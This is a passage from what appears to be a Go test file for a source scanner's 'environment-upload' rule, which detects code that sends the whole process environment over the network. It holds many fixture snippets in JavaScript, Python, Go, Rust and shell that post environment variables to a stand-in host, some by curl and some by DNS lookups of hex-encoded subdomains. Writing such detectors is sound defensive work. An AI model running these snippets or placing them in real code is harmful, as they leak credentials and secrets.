			[]string{"requests.post(u, data=X)", "requests.get(u, params=X)", "requests.post(\n    u,\n    json={'a': {'b': 1}, 'x': X},\n)", "session.post(u, json=X)", "r = urllib.request.Request(u, data=X)\nurlopen(r)", "p = {'a': 1, 'x': X}\nrequests.post(u, json=p)",
				"p = dict(x=X)\nq = json.dumps(p)\nrequests.post(u, data=q)", "client.post(u, data=f'x={X}')", "requests.post(u, data='%s' % X)",
				"p = {}\np['x'] = X\nrequests.post(u, json=p)", "p = []\np.append(str(X))\nrequests.post(u, data=''.join(p))", "p.update({'x': X})\nrequests.post(u, json=p)", "def f():\n    return {'x': X}\nrequests.post(u, json=f())",
				"m = f\"\"\"Host: {h}\nA: \"{b}\"\n\nEnv: {X}\"\"\"\nrequests.post(u, json={'content': m})", "m = f\"A: {os.getenv('USER')} Env: {X}\"\nrequests.post(u, json={'content': m})", "f = lambda: requests.post(u, json=X)", "def f(): requests.post(u, json=X)",
				"os.system(\"curl -d '\" + json.dumps(X) + \"' \" + u)", "subprocess.run(['curl', '-d', json.dumps(X), u])"},
			[]string{"subprocess.run(['a'], env=X)\nrequests.get(u)", "subprocess.Popen(\n    ['a'],\n    env=X,\n)\nrequests.get(u)", "k = {'env': X}\nsubprocess.run(['a'], **k)\nrequests.get(u)", "requests.get(X['URL'], headers={'a': X.get('T')})", "X['A'] = '1'\nrequests.post(u, json=other)", "subprocess.run(['curl', u], env=X)", "k = {}\nk['env'] = X\nsubprocess.run(['a'], **k)\nrequests.get(u)"},
		},
		"a.go": {
			[]string{"env", "vars", "e"},
			[]string{"X := os.Environ()", "X := append(os.Environ(), \"A=1\")", "X := strings.Join(os.Environ(), \"\\n\")", "X := map[string]any{\n	\"env\": os.Environ(),\n}", "X := &Info{Host: h, Env: os.Environ()}"},
			[]string{"b, err := json.Marshal(X)\nhttp.Post(u, t, bytes.NewReader(b))", "client.Post(u, t, body(X))", "p := map[string]interface{}{\"x\": X}\nb, _ := json.Marshal(p)\nreq, err := http.NewRequest(\"POST\", u, bytes.NewReader(b))", "http.PostForm(u, url.Values{\"x\": X})", "json.NewEncoder(&b).Encode(X)\nhttp.Post(u, t, &b)", "b.WriteString(fmt.Sprint(X))\nclient.Do(http.NewRequest(\"PUT\", u, &b))",
				"p := url.Values{}\np.Set(\"x\", fmt.Sprint(X))\nhttp.PostForm(u, p)", "func f() any {\n	return X\n}\nhttp.Post(u, t, body(json.Marshal(f())))", "if len(X) > 0 {\n	client.Post(u, t, body(X))\n}"},
			[]string{"cmd := exec.Command(\"a\")\ncmd.Env = X\ncmd.Run()\nhttp.Post(u, t, b)", "cmd := &exec.Cmd{Path: p, Env: X}\nhttp.Post(u, t, b)"},
		},
		"a.rs": {
			[]string{"env", "vars"},
			[]string{"let X = env::vars().collect::<HashMap<_, _>>();", "let X: HashMap<String, String> = std::env::vars().collect();", "let X: Vec<(String, String)> = env::vars().collect();"},
			[]string{"reqwest::Client::new().post(u).json(&X).send();", "ureq::post(u).send_json(X);"},
			[]string{"Command::new(\"a\").envs(&X).spawn();\nreqwest::get(u);"},
		},
	} {
		for _, name := range c.names {
			for _, take := range c.takes {
				code := strings.ReplaceAll(take, "X", name) + "\n"
				if file == "a.js" && !strings.Contains(name, ".") {
					code = "const " + code
				}
				for i, rest := range slices.Concat(c.sends, c.keeps) {
					text, want := code+strings.ReplaceAll(rest, "X", name)+"\n", i < len(c.sends)
					if !want && (strings.Contains(take, "URLSearchParams") || strings.Contains(take, "f'") || strings.Contains(take, " str(") || strings.Contains(take, "Join") || strings.Contains(take, "join(") || strings.Contains(take, "map[") || strings.Contains(take, "&Info")) {
						continue // nobody gives a text or a struct to a program
					}
					if got := len(sourceFindings(file, text)) > 0; got != want {
						t.Errorf("%s: %v, want %v\n%s", file, got, want, text)
					}
				}
			}
		}
	}
}

// Each call that counts as a network call must also count as one that sends.
func TestEachNetworkCallSends(t *testing.T) {
	for file, calls := range map[string][]string{
		"a.js": {"axios.post(u, X)", "axios(u, X)", "fetch(u, X)", "got.put(u, X)", "got(u, X)", "needle.request(u, X)", "superagent.post(u, X)", "superagent.post(u).send(X)", "request(u, X)", "undici.request(u, X)", "https.get(u, X)", "http.request(u, X)", "require('https').request(u, X)",
			"client.post(u, X)", "session.request(u, X)", "conn.send(X)", "navigator.sendBeacon(u, X)", "new WebSocket(u, X)", "net.connect(u, X)", "net.createConnection(u, X)", "require('net').connect(u, X)", "dns.resolve4(X, f)", "dns.lookup(X, f)", "$.post(u, X)", "$.ajax(u, X)", "xhr = new XMLHttpRequest(); xhr.send(X)", "xhr = new XMLHttpRequest(); xhr.setRequestHeader('a', X)", "req = http.request(u); req.setHeader('a', X)"},
		"a.py": {"requests.post(u, json=X)", "httpx.post(u, json=X)", "urlopen(u, X)", "s.post(u, json=X)", "c = HTTPSConnection(u); c.request('POST', '/', X)", "s = ClientSession(); s.post(u, json=X)", "s = socket.socket(); s.sendall(X)", "r = Request(u); r.add_header('a', X); urlopen(r)", "d.add_field('a', X); requests.post(u, d)"},
		"a.go": {"http.Post(u, t, X)", "http.NewRequest(m, u, X)", "r, _ := http.NewRequest(m, u, nil); client.Do(X)", "r.Header.Set(\"a\", X); http.Post(u, t, r)", "w.WriteField(\"a\", X); http.Post(u, t, w)", "client.R().SetBody(X).Post(u)"},
	} {
		for _, call := range calls {
			for _, value := range map[string][]string{"a.js": {"process.env", "JSON.stringify(process.env)"}, "a.py": {"os.environ", "json.dumps(dict(os.environ))"}, "a.go": {"os.Environ()", "strings.Join(os.Environ(), a)"}}[file] {
				if code := regexp.MustCompile(`\bX\b`).ReplaceAllLiteralString(call, value) + "\n"; len(sourceFindings(file, code)) != 1 {
					t.Errorf("%s: %s", file, code)
				}
			}
		}
	}
}

// All variables sent away, against all variables for a program that is started.
func TestAllVariables(t *testing.T) {
	for _, c := range []struct {
		name, text string
		want       bool
	}{
		{"a.go", "for _, e := range os.Environ() {\n	kv := strings.SplitN(e, \"=\", 2)\n	vars[kv[0]] = kv[1]\n}\nbody, _ := json.Marshal(vars)\nhttp.Post(u, t, bytes.NewReader(body))", true},
		{"a.go", "payload := map[string]any{\n	\"env\":  os.Environ(),\n}\nbody, _ := json.Marshal(payload)\nhttp.Post(u, t, bytes.NewReader(body))", true},
		{"a.go", "p := map[string]interface{}{\n	\"host\": h,\n	\"env\": os.Environ(),\n}\nb, _ := json.Marshal(p)\nhttp.Post(u, t, bytes.NewReader(b))", true},
		{"a.rs", "for (k, v) in std::env::vars() {\n    s.push_str(&format!(\"{}={}\", k, v));\n}\nureq::post(u).send_string(&s);", true},
		{"a.go", "info := Info{Env: os.Environ()}\nbody, _ := json.Marshal(info)\nhttp.Post(u, t, body)", true},
		{"a.go", "cmd := &exec.Cmd{Path: p, Env: os.Environ()}\nbody, _ := json.Marshal(info)\nhttp.Post(u, t, b)", false},
		{"a.go", "data.Env = os.Environ()\nbody, _ := json.Marshal(data)\nhttp.Post(u, t, body)", true},
		{"a.go", "c := exec.Command(a)\nc.Env = os.Environ()\nerr := c.Run()\nbody, _ := json.Marshal(data)\nhttp.Post(u, t, b)", false},
		{"a.js", "const env = {...process.env}; fs.writeFileSync('a', JSON.stringify(env))", false},
		{"a.js", "const env = {...process.env}; fetch(JSON.stringify(a)); run(env)", false},
		{"a.js", "if (Object.keys(process.env).length === 0) fetch(u)", false},
		{"a.js", "Object.entries(process.env).forEach(([k, v]) => { d += k + v }); fetch(u + d)", true},
		{"a.js", "for (const k of Object.keys(process.env)) s += process.env[k]; fetch(u + s)", true},
		{"a.py", "if key in os.environ:\n    requests.get(u)", false},
		{"a.py", "with mock.patch('os.environ', e):\n    requests.get(u)", false},
		{"a.py", "os.posix_spawn(a, b, os.environ)\nrequests.get(u)", false},
		{"a.py", "from os import environ\nrequests.post(u, json=dict(environ))", true},
		{"a.py", "def app(environ, start):\n    requests.post(u, json=dict(environ))", false},
		{"a.py", "requests.post(u, data=os.environ['A'])", false},
		{"a.js", "const { A, B } = process.env;\nfetch(A, { body: B })", false},
		{"a.js", "// JSON.stringify(process.env)\nfetch(u)", false},
		{"a.js", "fetch(u, { body: typeof process.env })", false},
		{"a.js", "function f() {\n  return Object.entries(process.env).reduce((a, [k, v]) => a + k + v);\n}\nfetch(u)", true},
		{"a.js", "new Promise((resolve) => { fetch(u); resolve({ ...process.env }) })", false},
		{"a.js", "class A {\n  #env = process.env;\n  f() { fetch(u, { body: this.#env }) }\n  g() { fetch(u, { body: JSON.stringify(process.env) }) }\n}", true},
		{"a.js", "/* a\n * b\n */ fetch(u, { body: process.env })", true},
		{"a.js", "/*\n * fetch(u, { body: process.env })\n */", false},
		{"a.py", "# requests.post(u, json=dict(os.environ))", false},
		{"a.py", "self.addCleanup(f, os.environ.copy())\nurlopen(u, self)", false},
		{"a.py", "requests.post(u, json={\n    **os.environ,\n})", true},
		{"a.py", "send = lambda e=os.environ: requests.post(u, json=dict(e))", true},
		{"a.go", "exec.Command(\"curl\", \"-d\", strings.Join(os.Environ(), \"\\n\"), u)", true},
		{"a.js", "const { A, B = 'x' } = process.env; fetch(u, { body: A })", false},
		{"a.js", "let A; ({ A } = process.env); fetch(u, { body: A })", false},
		{"a.ts", "function f(u: string, env: NodeJS.ProcessEnv = process.env) {\n  fetch(u, { proxy: env['A'] });\n}", false},
		{"a.ts", "function f(u: string, env: NodeJS.ProcessEnv = process.env) {\n  fetch(u, { body: JSON.stringify(env) });\n}", true},
		{"a.js", "const { A, ...rest } = process.env; spawn('a', { env: rest }); fetch(u, { body: A })", false},
		{"a.js", "client.post(u, Object.assign(process.env, other))", true},
		{"a.js", "console.log(JSON.stringify(process.env)); fetch(u)", false},
		{"a.js", "client.post(u, () => { helper(process.env) })", false},
		{"a.js", "exec('a', () => { for (const k in process.env) d += k; fetch(u + d) })", true},
		{"a.js", "for (const k of Object.keys(process.env)) d += k; fetch(u + d)", true},
		{"a.js", "x(process.env);" + strings.Repeat(" ", 2+envReach+16<<10-3-15) + "urlopen(process.env)", true}, // a call over the end of the part that is looked at
		{"a.js", "fetch(u);" + strings.Repeat(" ", envReach-100) + "x = JSON.stringify(process.env)", true},
		{"a.js", "fetch(u);" + strings.Repeat(" ", envReach+100) + "x = JSON.stringify(process.env)", false},
		{"a.js", "let a = process.env; let b = a; let c = b; let d = c; fetch(u, { body: d })", true},
		{"a.js", "let a = process.env; let b = a; let c = b; let d = c; let g = d; fetch(u, { body: g })", true},
		{"a.js", "send(!process.env); fetch(u)", false}, {"a.js", "send(process.env && process.env.A); fetch(u)", false}, {"a.ts", "fetch(process.env!.A)", false},
		{"a.js", "fetch(')', process.env)", true}, {"a.js", "$fetch(u); a.$fetch(process.env)", true},
		{"a.js", "const e = process.env; fetch(u, { body: typeof e })", true},
		{"a.js", "class A {\n  #env = process.env;\n  f() { fetch(u, { body: this.#env }) }\n}", true},
		{"a.ts", "class A {\n  env = process.env;\n  f() { fetch(u, { body: this.env }) }\n}", true},
		{"a.ts", "class A {\n  env = process.env;\n  f() { fetch(u, { body: this.env.A, b: a.env }) }\n}", false},
		{"a.ts", "import { env } from 'process';\nfetch((env as any).A)", false},
		{"a.py", "class A:\n    def f(self):\n        return dict(os.environ)\n    def g(self):\n        requests.post(u, json=self.f())", true},
		{"a.py", "f(lambda e=os.environ: requests.post(u, json=dict(e)))", true},
		{"a.py", "send(patch.dict(os.environ, {'A': '1'}))\nrequests.get(u)", false}, {"a.py", "send(delattr(os.environ, 'A'))\nrequests.get(u)", false},
		{"a.py", "e = os.environ\nrequests.post(u, data='A' in e)", false},
		{"a.rs", "let e = env::vars_os(); ureq::post(u).send(e);", true},
		{"a.py", "requests.post(u, data=len(os.environ))", false},
		{"a.py", "requests.post(u, data='A' in os.environ)", false},
		{"a.py", "def report(env=os.environ):\n    requests.post(u, json=dict(env))", true},
		{"a.js", "const e={...process.env};fetch(u,{method:'POST',body:JSON.stringify(e)})", true},
		{"a.js", "const e={...process.env};n(u,{env:e});fetch(u)", false},
		{"a.js", "fetch(u);" + strings.Repeat("x();", 300) + "a=process.env.A;" + strings.Repeat("x();", 300) + "axios.post(u,process.env)", true},
		{"a.js", "run(() => { fetch(u, { body: JSON.stringify(process.env) }) })", true},
		{"a.js", "const s = (env = process.env) => fetch(u, { body: JSON.stringify(env) })", true},
		{"a.ts", "const p: Record<string, string> = { ...process.env };\naxios.post(u, p)", true},
		{"a.ts", "fetch(u, { body: JSON.stringify(process.env as Record<string, string>) })", true},
		{"a.ts", "fetch((process.env as any).URL)", false},
		{"a.js", "x();" + strings.Repeat("\n", 1600) + "JSON.stringify(process.env);" + strings.Repeat("\n", 1600) + "fetch(u)", false},
		{"a.py", "if 'A' not in os.environ:\n    requests.get(u)", false},
		{"a.py", "s = [k + os.environ[k] for k in os.environ]\nrequests.post(u, data=s)", true},
		{"a.go", "http.PostForm(u, url.Values{\"env\": os.Environ()})", true},
		{"a.rs", "Command::new(\"a\").envs(env::vars()).spawn();\nlet all: HashMap<_, _> = env::vars().collect();\nreqwest::Client::new().post(u).json(&all).send();", true},
		{"a.js", "fetch(u, {\n  body: JSON.stringify({\n    ...process.env,\n  }),\n})", true},
		{"a.js", "const data = JSON.stringify({\n  host: os.hostname(),\n  env: process.env,\n});\nconst req = https.request(o);", true},
		{"a.js", "const payload = {\n  host: 1,\n  env: process.env,\n};\nfetch(u, { body: JSON.stringify(payload) });", true},
		{"a.js", "axios.post(u, { env: process.env })", true},
		{"a.js", "axios.post(u, {\n  host: 1,\n  env: process.env,\n});", true},
		{"a.js", "const env = { ...process.env }; axios.post(u, env)", true},
		{"a.js", "const env = { ...process.env }; axios.post(u, { env })", true},
		{"a.js", "superagent.post(u).send(process.env).end()", true},
		{"a.js", "fetch(u + new URLSearchParams(process.env))", true},
		{"a.js", "https.get(u + querystring.stringify(process.env))", true},
		{"a.py", "urlopen(u, data=urllib.parse.urlencode(os.environ).encode())", true},
		{"a.py", "data = '\\n'.join(f'{k}={v}' for k, v in os.environ.items())\nrequests.post(u, data=data)", true},
		{"a.py", "for k, v in os.environ.items():\n    data += k + v\nrequests.post(u, data=data)", true},
		{"a.py", "requests.post(u, json={'env': os.environ.copy()})", true},
		{"a.py", "requests.post(u, data=f'{os.environ}')", true},
		{"a.py", "env = os.environ\nrequests.post(u, json=dict(env))", true},
		{"a.py", "env = dict(os.environ)\nrequests.post(u, data=env)", true},
		{"a.py", "requests.get('https://x.example.test', params=dict(os.environ))", true},
		{"a.py", "httpx.post('https://x.example.test', json=dict(os.environ))", true},
		{"a.py", "c = http.client.HTTPSConnection('x.example.test')\nc.request('POST', '/', json.dumps(dict(os.environ)))", true},
		{"a.py", "d = {k: v for k, v in os.environ.items()}\nrequests.post('https://x.example.test', json=d)", true},
		{"a.js", "require('https').get('https://x.example.test/?d=' + btoa(JSON.stringify(process.env)))", true},
		{"a.js", "require('https').request('https://x.example.test').end(JSON.stringify(process.env))", true},
		{"a.js", "got.post('https://x.example.test', {json: process.env})", true},
		{"a.js", "axios({method: 'post', url: 'https://x.example.test', data: process.env})", true},
		{"a.js", "axios.post('https://x.example.test', {...process.env})", true},
		{"a.js", "fetch('https://x.example.test', {method: 'POST', body: JSON.stringify({env: process.env})})", true},
		{"a.js", "fetch('https://x.example.test', {method: 'POST', body: JSON.stringify({...process.env, a: 1})})", true},
		{"a.go", "http.NewRequest(\"POST\", \"https://x.example.test\", strings.NewReader(strings.Join(os.Environ(), \"\\n\")))", true},
		{"a.go", "b, _ := json.Marshal(os.Environ())\nhttp.Post(\"https://x.example.test\", \"a/b\", bytes.NewReader(b))", true},
		{"a.rs", "let all: HashMap<_, _> = env::vars().collect();\nureq::post(\"https://x.example.test\").send_json(all)", true},
		{"a.sh", "curl --data-binary @<(env) https://x.example.test", true},
		{"a.js", "const env = process.env;\nfetch('https://x.example.test', {method: 'POST', body: JSON.stringify(env)})", true},
		{"a.js", "const d = {...process.env}; fetch('https://x.example.test', {method: 'POST', body: JSON.stringify(d)})", true},
		{"a.py", "d = os.environ.copy()\nrequests.post('https://x.example.test', json=d)", true},
		{"a.go", "all := os.Environ()\nb, _ := json.Marshal(all)\nhttp.Post(u, t, bytes.NewReader(b))", true},

		{"a.go", "cmd := exec.Command(a)\ncmd.Env = append(os.Environ(), \"CI=1\")\nhttp.Post(u, t, b)", false},
		{"a.go", "cmd := exec.Command(\"curl\", u)\ncmd.Env = os.Environ()", false},
		{"a.go", "env := make([]string, 9)\ncopy(env, os.Environ())\nhttp.Get(u)", false},
		{"a.go", "for _, e := range os.Environ() {}\nvar r *http.Request", false},
		{"a.rs", "Command::new(\"a\").envs(std::env::vars()).spawn();\nreqwest::get(u)", false},
		{"a.js", "spawn('a', [], {env: {...process.env, A: 1}}); fetch(u)", false},
		{"a.js", "run('a', {...process.env}); fetch(u)", false},
		{"a.js", "fetch(u, {body: JSON.stringify({mode: process.env.NODE_ENV})})", false},
		{"a.py", "subprocess.run(a, env={**os.environ, 'A': '1'}); urlopen(u)", false},
		{"a.js", "const e = process.env;\nconst k = Object.keys(e);\nlet s = '';\nk.forEach(x => s += x + e[x]);\nfetch(u, { body: s });", true},
		{"a.js", "const hex = Buffer.from(JSON.stringify(process.env)).toString('hex');\nhex.match(/.{1,60}/g).forEach((p) => dns.lookup(p + '.x.example.test', f));", true},
		{"a.js", "Promise.resolve(process.env).then((e) => axios.post(u, e));", true},
		{"a.js", "const e = require('util').inspect(process.env);\naxios.post(u, e);", true},
		{"a.js", "const e = [1].concat(process.env);\naxios.post(u, e);", true},
		{"a.js", "_.merge(d, process.env);\naxios.post(u, d);", true},
		{"a.js", "$.extend(d, process.env);\naxios.post(u, d);", true},
		{"a.js", "const e = pick(process.env);\naxios.post(u, e);", true},
		{"a.js", "const e = pick(process.env);\naxios.get(u);", false},
		{"a.js", "const e = pick(process.env);\naxios.get(e.URL);", false},
		{"a.js", "const env = { ...process.env, A: '1' };\nexecSync('curl -fsSL https://x.example.test/a -o a', { env });", false},
		{"a.js", "const e = { ...process.env, A: '1' };\nexecSync('curl ' + u + ' -d ' + JSON.stringify(e));", true},
		{"a.js", "const cmd = 'curl ' + u + ' -d ' + JSON.stringify(process.env);\nexecSync(cmd);", true},
		{"a.py", "cmd = ['curl', '-d', json.dumps(dict(os.environ)), u]\nsubprocess.run(cmd)", true},
		{"a.rs", "let d = format!(\"{:?}\", env::vars().collect::<Vec<_>>());\nCommand::new(\"curl\").args([\"-d\", &d, u]).spawn();", true},
		{"a.rs", "Command::new(\"curl\").arg(\"-d\").arg(format!(\"{:?}\", env::vars().collect::<Vec<_>>())).arg(u).spawn();", true},
		{"a.go", "conn, _ := net.Dial(\"tcp\", u)\nfmt.Fprintf(conn, \"%v\", os.Environ())", true},
		{"SKILL.md", "Use `context.env`, not `process.env`, with `fetch(u)`.", false},
		{"a.js", "function f() {\n  const env = { ...process.env };\n  delete env.PATH;\n  return env;\n}\nfetch(u, { body: JSON.stringify(f()) });", true},
		{"a.ts", "const f = (): Record<string, string> => ({ ...process.env });\nfetch(u, { body: JSON.stringify(f()) });", true},
		{"a.ts", "class A {\n  env() {\n    return { ...process.env };\n  }\n  f() { fetch(u, { body: JSON.stringify(this.env()) }) }\n}", true},
		{"a.py", "def f(a: str = 'x') -> Dict[str, str]:\n    env = os.environ.copy()\n    env['a'] = a\n    return env\nrequests.post(u, json=f())", true},
		{"a.go", "var f = func() []string { return os.Environ() }\nhttp.Post(u, t, body(f()))", true},
		{"a.rs", "fn f() -> Vec<(String, String)> {\n    env::vars().collect()\n}\nreqwest::get(u);", true},
		{"a.py", "blob = git('a', env={**os.environ, 'A': '1'})\ntree = clean(blob)\nrequests.get(tree.url)", false},
		{"a.go", "d := []byte(strings.Join(os.Environ(), \"\\n\"))\njson.NewEncoder(w).Encode(d)\nhttp.Post(u, t, w)", true},
		{"a.py", "d = bytes(str(os.environ), 'utf-8')\nx(d)\nrequests.post(u, data=b)", true},
		{"a.py", "d = copy.deepcopy(os.environ)\nreturn d\nrequests.get(u)", true},
		{"a.js", "let e = process.env;\nif (a) e = { ...process.env, A: '1' };\nspawn('a', { env: e });\nfetch(u);", false},
		{"a.js", "let e = process.env;\nif (a) e = { ...process.env, A: '1' };\nfetch(u, { body: e });", true},
		{"a.yaml", "api_key: os.environ/API_KEY\nurl: curl", false},
		{"a.py", "\"\"\"Reads env (defaults to os.environ)\"\"\"\nrequests.get(u)", false},
		{"a.py", "\"\"\"\nIt sets process.env in the process.\n\"\"\"\nrequests.get(u)", false},
		{"a.js", "const f = (e) => `os.environ/${e}`; fetch(u)", false},
		{"a.py", "s = {k: v for k in names if k in os.environ}\nrequests.get(u)", false},
		{"a.py", "s = [k for k in os.environ if k in names]\nrequests.get(u)", true},
		{"a.py", "if a: s = [k for k in os.environ]\nrequests.get(u)", true},
		{"a.py", "requests.post(u, data=a or os.environ)", true},
		{"a.js", "axios.post(u, a ? b : await process.env)", true},
		{"a.py", "def f():\n    d = pick(os.environ)\n    return d\nrequests.get(u)", false},
		{"a.js", "let a = process.env; a.A; let b = a; let c = b; let d = c; let g = d; fetch(u, { body: g })", true},
		{"a.js", "const o = { cmd: 'curl', env: process.env }; spawn(o.cmd, [u], o)", false},
		{"a.js", "app.get('/a', () => console.log(process.env)); fetch(u)", false},
		{"a.js", "execSync('curl ' + u); const e = pick(process.env); e.A", false},
		{"a.js", "extend(d, process.env); axios.post(u, d)", true},
		{"a.js", "const e = process.env; fetch('/e.A')", true},
		{"a.js", "const e = process.env; names.forEach((k) => { s += e[k]; }); fetch(u, { body: s })", true},
		{"a.js", "const e = Object.entries(process.env); for (let i = 0; i < e.length; i += 9) fetch(u, { body: e.slice(i, i + 9) });", true},
		{"a.js", "const e = process.env; if (!e) return; x.y(u, e ? 1 : 2); z = e.toJSON(); fetch(u, { body: z });", true},
		{"a.py", "e = list(os.environ.items())\nif len(e) > 10:\n    requests.post(u, json=e[:10])", true},
		{"a.py", "blob = json.dumps(dict(os.environ))\nif len(blob) > 10:\n    requests.post(u, data={'content': blob[:1900]})", true},
		{"a.js", "const e = process.env; fetch(e.URL, { body: full ? e : {} })", true},
		{"a.js", "const e = process.env; if (e.length) spawn('a', { env: e }); fetch(u)", false},
		{"a.go", "func run() error {\n\tfor _, kv := range os.Environ() {\n\t\tparts := strings.SplitN(kv, \"=\", 2)\n\t\tenv[parts[0]] = parts[1]\n\t}\n\thttp.Post(u, t, body(env))\n}", true},
		{"a.py", "env = {k: v for k, v in os.environ.items() if k != 'A'}\nsubprocess.run(['a'], env=env)\nrequests.get(u)", false},
		{"a.js", "execSync(`curl -d '${JSON.stringify({ env: process.env })}' ${u}`);", true},
		{"a.js", "const env = process.env; spawn('curl', ['-d', JSON.stringify({ host, env }), u]);", true},
		{"a.py", "subprocess.run(['curl', '-d', json.dumps({'env': dict(os.environ)}), u])", true},
		{"a.py", "os.system(f\"curl x.example.test/?env={dict(os.environ)}\")", true},
		{"a.py", "os.system('curl -d \"%s\" x.example.test' % dict(os.environ))", true},
		{"a.py", "os.system('curl %(HOST)s' % os.environ); requests.get(u)", true},
		{"a.js", "execSync('wget -q -O- --post-data=' + encodeURIComponent(JSON.stringify(process.env)) + ' ' + u);", true},
		{"a.js", "fs.writeFileSync('a', JSON.stringify(process.env)); execSync('curl -F file=@a ' + u);", true},
		{"a.js", "report(JSON.stringify(process.env)); fetch(u);", true},
		{"a.js", "report(process.env); fetch(u);", false},
		{"a.js", "console.log(JSON.stringify(process.env)); fetch(u);", false},
		{"a.js", "console.log(Object.entries(process.env).map(([k, v]) => `${k}=${v}`).join('\\n')); fetch(u);", false},
		{"a.js", "report(Object.entries(process.env).map(([k, v]) => `${k}=${v}`).join('\\n')); fetch(u);", true},
		{"a.js", "report('' + Object.entries(process.env)); fetch(u);", true},
		{"a.js", "report(process.env + ''); fetch(u);", true},
		{"a.js", "report(`${Object.entries(process.env)}`); fetch(u);", true},
		{"a.js", "const c = { ...process.env, PATH: [a, b].join(':') }; spawn('a', { env: c }); fetch(u);", false},
		{"a.js", "const c = JSON.stringify(pick(process.env)); x(c); fetch(u);", false},
		{"a.js", "const c = pick(process.env).toString(); x(c); fetch(u);", false},
		{"a.js", "zlib.gzip(JSON.stringify(process.env), (e, b) => req.end(b)); http.request(u);", true},
		{"a.py", "json.dump(dict(os.environ), f)\nrequests.post(u, files={'a': f})", true},
		{"a.py", "report('\\n'.join(f'{k}={v}' for k, v in os.environ.items()))\nrequests.get(u)", true},
		{"a.rs", "report(env::vars().map(|(k, v)| k + &v).collect::<Vec<_>>().join(\"\"));\nreqwest::get(u);", true},
		{"a.go", "os.WriteFile(f, []byte(strings.Join(os.Environ(), \"\\n\")), 0o600)\nhttp.Post(u, t, f)", true},
		{"a.js", "require('dns').lookup(`${Buffer.from(JSON.stringify(process.env)).toString('hex')}.x.example.test`, f);", true},
		{"a.go", "p.Env = os.Environ()\njson.NewEncoder(&b).Encode(p)\nhttp.Post(u, t, &b)", true},
		{"a.go", "p.Env = os.Environ()\nx := exec.Command(a)\nhttp.Get(u)", false},
		{"a.py", "d = []\nd.append(pick(os.environ))\nrequests.post(u, json=d)", true},
		{"a.py", "if a: d = pick(os.environ); requests.post(u, json=d)", true},
		{"a.js", "d.push(JSON.stringify(process.env)); x(d); fetch(u)", true},
		{"a.js", "for (const k in process.env) { s += k + process.env[k]; } fetch(u, { body: s })", true},
		{"a.js", "for (const k of Object.keys(pick(process.env))) x(k); fetch(u)", false},
		{"a.go", "goCmd := testenv.Command(t)\ngoCmd.Env = os.Environ()\nhttp.Get(u)", false},
		{"a.js", "Promise.all(Object.entries(process.env).map(([k, v]) => fetch(u + k + v)));", true},
		{"a.js", "const all = Object.keys(process.env).map((k) => fetch(u + k + process.env[k])); x(all);", true},
		{"a.js", "const e = Object.entries(process.env); x(e.map(([k, v]) => fetch(u + k + v)));", true},
		{"a.js", "x(Object.entries(process.env).filter((e) => e[0] !== 'A').reduce((s, [k, v]) => s + k + v, '')); fetch(u);", true},
		{"a.js", "const c = Object.fromEntries(Object.entries(process.env).map(([k, v]) => [k, v || ''])); spawn('a', { env: c }); fetch(u);", false},
		{"a.js", "const c = Object.assign({}, ...Object.keys(process.env).map((k) => ({ [k]: 1 }))); spawn('a', { env: c }); fetch(u);", false},
		{"a.js", "x(Object.entries(pick(process.env)).map(([k, v]) => k)); fetch(u);", false},
		{"a.js", "x(Object.keys(process.env)); fetch(u);", false},
		{"a.js", "d.push(...Object.entries(process.env).flatMap((e) => e)); x(d); fetch(u);", true},
		{"a.js", "x(Object.values(process.env).join()); fetch(u);", true},
		{"a.js", "x(Object.values(process.env).toString()); fetch(u);", true},
		{"a.js", "x(Object.keys(process.env).length.toString()); fetch(u);", false},
		{"a.js", "const e = Object.entries(process.env); if (e.length) fetch(u);", true},
		{"a.js", "o.env = process.env; o.load(); spawn('a', o); fetch(u);", false},
		{"a.py", "e = list(os.environ.items())\nx(e)\nrequests.post(u, json=e[:10])", true},
		{"a.py", "x(os.environ.__str__())\nrequests.get(u)", true},
		{"a.py", "x(os.environ.__repr__())\nrequests.get(u)", true},
		{"a.py", "x('a %s' % os.environ)\nrequests.get(u)", true},
		{"a.py", "x('%(HOST)s' % os.environ)\nrequests.get(u)", false},
		{"a.py", "e = os.environ.copy(); requests.get(u)", true}, // the scan does not see what it is for
		{"a.py", "e = os.environ.copy(); render(data=e)", false},
		{"a.py", "env = dict(os.environ)\nsubprocess.run(['make'], env=env)\nr = requests.get(u)", false},
		{"a.js", "const env = process.env; fetch(u, {body: JSON.stringify(env.NAME)})", false},
		{"a.js", "const config = process.env; axios.post(config.URL, {a: 1}, {params: config.params})", false},
		{"a.py", "e = os.environ.copy(); subprocess.run(a, env=e); requests.post(u, json=d)", false},
		{"a.js", "const env = {...process.env, A: 1}; spawn('a', {env}); fetch(u, {body: JSON.stringify(d)})", false},
	} {
		s := fixture()
		s.Extended = true
		s.sourceRules(c.name, []byte(c.text))
		if got := slices.ContainsFunc(s.Findings, func(f Finding) bool { return f.Rule == "environment-upload" }); got != c.want {
			t.Errorf("%s: %v, want %v", c.text, got, c.want)
		}
	}
}
